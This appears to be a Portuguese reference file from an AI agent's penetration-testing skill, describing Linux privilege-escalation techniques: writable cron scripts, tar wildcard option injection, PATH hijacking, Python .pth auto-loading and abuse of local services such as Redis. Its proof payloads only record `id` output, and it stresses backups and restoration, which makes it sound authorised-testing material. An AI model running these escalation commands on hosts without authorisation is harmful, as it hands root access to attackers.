# Tarefas agendadas, wildcard, PATH, carga automática e serviços locais

Serve ao passo 8 do `SKILL.md`. Quase tudo aqui altera o host: vale o gate de alteração, cópia antes e restauração depois. A carga de prova é sempre a mesma, gravar a saída de `id` num arquivo seu:

```bash
id > /dev/shm/pt-<id>-prova.txt
```

Ao fim: `cat /dev/shm/pt-<id>-prova.txt` (deve mostrar `uid=0`), copie para o `log.md` e `rm`.

## Script de tarefa gravável

Conferência: quem executa (crontab de root, unit sem `User=`), e se você grava no script ou no diretório.

```bash
ls -la <script>; namei -l <script>
cp -p <script> /dev/shm/pt-<id>-orig && stat -c '%U:%G %a %y' <script>     # cópia e metadados
echo 'id > /dev/shm/pt-<id>-prova.txt' >> <script>
# após a execução da tarefa:
cat /dev/shm/pt-<id>-orig > <script>                                       # restaura conteúdo sem trocar dono nem modo
cmp <script> /dev/shm/pt-<id>-orig && rm /dev/shm/pt-<id>-orig
```

Restaurar com `cat >` em vez de `cp` ou `mv` preserva inode, dono e permissões do arquivo original. Se só o diretório é gravável (substituir o arquivo), o arquivo novo terá você como dono: registre isso, porque a restauração perfeita exige root.

Acrescente ao fim do script; não substitua o conteúdo: a tarefa de produção continua fazendo o que fazia.

## Wildcard

Tarefa de root roda `tar … *`, `rsync … *` ou `chown … *` num diretório gravável por você. Arquivos cujo nome começa com `--` viram opções.

```bash
cd <diretorio_da_tarefa>
printf 'id > /dev/shm/pt-<id>-prova.txt\n' > pt-<id>.sh
touch -- '--checkpoint=1' '--checkpoint-action=exec=sh pt-<id>.sh'
# após a execução:
rm -- '--checkpoint=1' '--checkpoint-action=exec=sh pt-<id>.sh' pt-<id>.sh
```

Os três arquivos entram no backup que a tarefa gera naquela execução: registre como alteração residual (o arquivo de backup do cliente contém os seus arquivos de prova).

## PATH

Binário SUID, regra de sudo sem `secure_path` ou tarefa que chama um comando sem caminho absoluto.

```bash
mkdir /dev/shm/pt-<id>-bin
printf '#!/bin/sh\nid > /dev/shm/pt-<id>-prova.txt\n' > /dev/shm/pt-<id>-bin/<comando_chamado>
chmod +x /dev/shm/pt-<id>-bin/<comando_chamado>
PATH=/dev/shm/pt-<id>-bin:$PATH <binario_vulneravel>
rm -r /dev/shm/pt-<id>-bin
```

Defina o `PATH` só na linha do comando, não com `export`: a sessão inteira passaria a resolver o comando falso. Para tarefa de cron, o `PATH` que vale é o do crontab; o truque só existe se um diretório desse `PATH` é gravável por você.

## Carga automática de interpretador

Processo de root invoca um interpretador que carrega arquivos de um diretório gravável por você.

```bash
python3 -c 'import site, sys; print(site.getsitepackages(), sys.path)'
find / -xdev -type d \( -name site-packages -o -name dist-packages \) -writable 2>/dev/null
```

Python executa linhas que começam com `import` em qualquer `.pth` de `site-packages`:

```bash
echo 'import os; os.getuid()==0 and os.system("id > /dev/shm/pt-<id>-prova.txt")' > <site-packages>/pt-<id>.pth
# após o processo de root iniciar um Python:
rm <site-packages>/pt-<id>.pth
```

O `.pth` roda em **todo** Python do host enquanto existir, de qualquer usuário: a condição `getuid()==0` limita o efeito, e a remoção é imediata após a prova. Outras formas da mesma classe: diretório de plugins que um PHP de root inclui, módulo em `NODE_PATH`, biblioteca em diretório do `ld.so.conf` gravável.

## Sockets e serviços locais

```bash
ss -tlnp; ss -xlnp
ls -la /run/docker.sock /var/run/docker.sock 2>/dev/null
```

- **Socket do Docker gravável:** equivale a root; prova em [vetores-arquivos-grupos-nfs.md](vetores-arquivos-grupos-nfs.md), seção do grupo docker.
- **Serviço de root em loopback** (banco, Redis, painel, API interna): a exploração é a da tecnologia do serviço. Redis sem senha rodando como root escreve arquivo arbitrário via `CONFIG SET dir` e `SAVE`, o que altera a configuração do serviço em memória: anote `CONFIG GET dir` e `dbfilename` antes e restaure depois. Para atacar o serviço a partir da máquina de ataque, `pivoting-tunneling`.
- **Unit de systemd gravável:** editar `ExecStart` só tem efeito após `daemon-reload` e reinício, que em geral você não pode disparar. Sem isso, é "presente, não disparada".
- **D-Bus:** `busctl list` e `busctl introspect <serviço> <objeto>` mostram métodos; método privilegiado sem checagem de polkit é raro e específico. Registre o serviço e a versão para `cve-watch`.
